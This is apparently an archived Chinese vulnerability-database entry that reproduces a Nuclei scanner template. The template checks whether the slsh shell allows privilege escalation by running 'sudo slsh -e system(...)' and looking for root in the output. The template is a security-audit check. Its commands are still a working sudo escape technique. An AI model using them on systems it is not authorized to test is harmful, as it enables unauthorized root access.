---
title: 'privesc-slsh: slsh - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: slsh
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-slsh.yaml
biupoc_url: https://poc.biu.life/ti/ykbb1s2oHbYDnwwTWkfkpsBtO4nIoN_WdO5Zo6cnkK_FKIRZKGzlKKPMibLPwggx4O8bZr-BQOxZLY_ZhQ
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-slsh.yaml
- https://mygit.osfipin.com/release/139076779
- https://www.piwheels.org/logs/0000/1146/3624.txt
---

# privesc-slsh: slsh - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ykbb1s2oHbYDnwwTWkfkpsBtO4nIoN_WdO5Zo6cnkK_FKIRZKGzlKKPMibLPwggx4O8bZr-BQOxZLY_ZhQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：slsh
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

slsh is a command-line shell that is designed to provide a secure environment for executing shell commands. It is often used in scenarios where security and privilege separation are important, such as in web hosting environments or when running untrusted code. slsh aims to provide a secure and restricted shell environment for executing commands.

## PoC

```yaml
id: privesc-slsh

info:
  name: slsh - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    slsh is a command-line shell that is designed to provide a secure environment for executing shell commands. It is often used in scenarios where security and privilege separation are important, such as in web hosting environments or when running untrusted code. slsh aims to provide a secure and restricted shell environment for executing commands.
  reference:
    - https://gtfobins.github.io/gtfobins/slsh/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,slsh,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      slsh -e 'system("whoami")'

  - engine:
      - sh
      - bash
    source: |
      sudo slsh -e 'system("whoami")'

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 4b0a00483046022100e9353f8b0fad79f74ae7745597c14bfb189c835d6e6e03119acf847a20941ccb022100b7db14742498e532740c5999723faf78360626273dba735f217b5a956ccf23b0:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-slsh-slsh-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-slsh-slsh-privilege-escalation.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-slsh.yaml
- https://mygit.osfipin.com/release/139076779
- https://www.piwheels.org/logs/0000/1146/3624.txt
